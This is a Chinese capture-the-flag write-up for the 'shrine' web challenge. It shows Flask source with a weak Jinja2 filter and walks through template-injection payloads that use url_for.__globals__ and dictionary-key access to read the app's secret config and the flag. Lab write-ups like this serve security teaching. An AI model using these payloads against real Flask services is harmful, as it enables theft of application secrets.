---
layout: null
---

{% raw %}

### 题目名称：shrine

题目来源：CTFHub（原题：2018-TokyoWesterns-Web-shrine）

题目类别：Web

题目描述：

![shrine 首页](Ch-ph-wp42-1.jpg)

首页直接把源码打出来了（刷新几次可能返回 pyc 字节码，多刷或者用 view-source 就能拿到文本）：

```python
import flask
import os

app = flask.Flask(__name__)

app.config['FLAG'] = os.environ.pop('FLAG')


@app.route('/')
def index():
    return open(__file__).read()


@app.route('/shrine/<path:shrine>')
def shrine(shrine):

    def safe_jinja(s):
        s = s.replace('(', '').replace(')', '')
        blacklist = ['config', 'self']
        return ''.join(['{{% set {}=None%}}'.format(c) for c in blacklist]) + s

    return flask.render_template_string(safe_jinja(shrine))


if __name__ == '__main__':
    app.run(debug=True, port=80)
```

### 解题思路

首页是 open(__file__).read()，所以源码直接给了。flag 存在 app.config['FLAG'] 里，入口是 /shrine/<path:shrine>，它会把你传的内容丢进 render_template_string，典型的 Jinja2 SSTI。

safe_jinja 做了两件事：删掉左右括号，以及在开头插入 {% set config=None%}{% set self=None%}。前者挡住了函数调用，后者只把 config 和 self 这两个模板变量置空，并不过滤同名字符串。

所以括号删了没关系，Jinja2 的下标用方括号；config 被置空也没关系，写成 ['config'] 这种字典键就行，它不是变量名，set 管不到。self 用不上就不用，改从 url_for 走：url_for 是 Jinja2 内置的全局函数，它的 __globals__ 里有 current_app，也就是当前的 Flask 应用对象。

### 详细步骤

1. 先确认是 SSTI

    ```
    /shrine/{{7*7}}
    ```

    返回 49，确认模板被执行

2. 拿 url_for 的全局命名空间

    ```
    /shrine/{{url_for.__globals__['current_app']}}
    ```

    返回 <Flask 'app'>，拿到应用对象

3. 用字符串键绕过 config 置空

    ```
    /shrine/{{url_for.__globals__['current_app']['config']}}
    ```

    返回整个 Config 字典，说明 ['config'] 这种字典键不受 {% set config=None%} 影响

    （也可以用 'con'~'fig' 字符串拼接，效果一样）

4. 取 FLAG

    ```
    /shrine/{{url_for.__globals__['current_app']['config']['FLAG']}}
    ```

    返回 ctfhub{bef564dcfb3f8eb427746a9e}，获得flag

### Payload

```
/shrine/{{url_for.__globals__['current_app']['config']['FLAG']}}
```

### flag

ctfhub{bef564dcfb3f8eb427746a9e}

### 总结&反思
{% endraw %}
